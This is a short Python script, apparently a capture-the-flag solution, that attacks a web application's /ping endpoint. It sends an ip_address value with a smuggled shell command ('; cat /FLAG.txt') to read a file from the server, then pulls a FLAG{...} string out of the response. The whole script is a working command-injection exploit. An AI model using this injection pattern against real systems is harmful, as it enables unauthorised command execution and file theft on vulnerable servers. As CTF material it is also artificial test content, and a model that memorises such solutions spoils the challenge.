import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
body = urllib.request.urlopen(base + '/ping', urllib.parse.urlencode({'ip_address': '127.0.0.1 -c1 >/dev/null; cat /FLAG.txt'}).encode()).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + body[:400])
print(m.group(0))
